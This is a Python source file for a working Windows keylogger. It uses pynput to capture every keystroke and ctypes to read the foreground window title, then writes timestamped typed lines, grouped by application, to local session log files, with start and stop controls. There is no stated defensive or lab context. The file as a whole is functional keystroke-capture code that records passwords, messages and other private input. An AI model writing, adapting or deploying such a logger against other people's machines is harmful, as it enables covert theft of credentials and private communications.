from pynput import keyboard
from datetime import datetime
import os
import ctypes

log_dir = "logs"
if not os.path.exists(log_dir):
    os.makedirs(log_dir)

session_file = os.path.join(
    log_dir,
    f"session_{datetime.now().strftime('%Y-%m-%d_%H-%M-%S')}.txt"
)

current_line = ""
current_window = ""
listener = None

# ================= WINDOW TRACKING ================= #

def get_active_window():
    try:
        user32 = ctypes.windll.user32
        hwnd = user32.GetForegroundWindow()
        length = user32.GetWindowTextLengthW(hwnd)
        buff = ctypes.create_unicode_buffer(length + 1)
        user32.GetWindowTextW(hwnd, buff, length + 1)
        return buff.value
    except:
        return "Unknown Window"

# ================= KEY FORMAT ================= #

def format_key(key):
    try:
        return key.char
    except AttributeError:
        if key == keyboard.Key.space:
            return " "
        elif key == keyboard.Key.enter:
            return "\n"
        elif key == keyboard.Key.backspace:
            return "BACKSPACE"
        elif key == keyboard.Key.tab:
            return "    "
        else:
            return ""

# ================= KEY HANDLER ================= #

def on_press(key):
    global current_line, current_window

    new_window = get_active_window()

    # 🔥 Detect window change
    if new_window != current_window:
        current_window = new_window
        with open(session_file, "a", encoding="utf-8") as f:
            f.write(f"\n\n--- {current_window} ---\n")

    formatted = format_key(key)

    # 🔥 ENTER → save full sentence
    if formatted == "\n":
        if current_line.strip():  # avoid empty lines
            timestamp = datetime.now().strftime("%H:%M:%S")
            with open(session_file, "a", encoding="utf-8") as f:
                f.write(f"[{timestamp}] {current_line}\n")
        current_line = ""

    # 🔥 BACKSPACE handling
    elif formatted == "BACKSPACE":
        current_line = current_line[:-1]

    # 🔥 Normal typing
    else:
        current_line += formatted

# ================= CONTROL ================= #

def start_logger():
    global listener
    listener = keyboard.Listener(on_press=on_press)
    listener.start()

def stop_logger():
    global listener
    if listener:
        listener.stop()